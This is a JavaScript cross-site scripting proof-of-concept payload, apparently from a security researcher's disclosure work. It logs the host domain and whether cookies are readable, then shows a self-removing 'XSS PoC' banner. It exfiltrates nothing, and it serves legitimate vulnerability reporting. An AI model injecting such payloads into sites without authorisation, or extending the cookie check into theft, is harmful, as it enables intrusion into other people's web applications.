(function () {
    var BRAND = 'D4N-SIGNAL';
    var TEST_ALIAS = 'd4n.p8asfvma5z@signalfisherresearch.com';
    var HANDLE = 'D4N';

    console.log(
        '%c[' + BRAND + '] remote script executed',
        'color:#00FF88;font-family:monospace;font-size:14px;font-weight:bold;'
    );
    console.log('test account: ' + TEST_ALIAS);
    console.log('handle: ' + HANDLE);
    console.log('origin: ' + document.domain);
    console.log('cookie readable: ' + (document.cookie ? 'yes' : 'no'));

    var el = document.createElement('div');
    el.setAttribute('data-tag', 'signalfisher-xss');
    el.style.position = 'fixed';
    el.style.bottom = '12px';
    el.style.right = '12px';
    el.style.padding = '6px 12px';
    el.style.background = 'rgba(10,10,10,0.92)';
    el.style.color = '#00FF88';
    el.style.fontFamily = "'Courier New',monospace";
    el.style.fontSize = '12px';
    el.style.border = '1px solid #00FF88';
    el.style.borderRadius = '4px';
    el.style.zIndex = '2147483647';
    el.style.pointerEvents = 'none';
    el.style.userSelect = 'none';
    el.textContent = 'XSS PoC · ' + BRAND + ' · ' + document.domain;
    document.body.appendChild(el);

    setTimeout(function () {
        if (el.parentNode) el.parentNode.removeChild(el);
    }, 8000);
})();
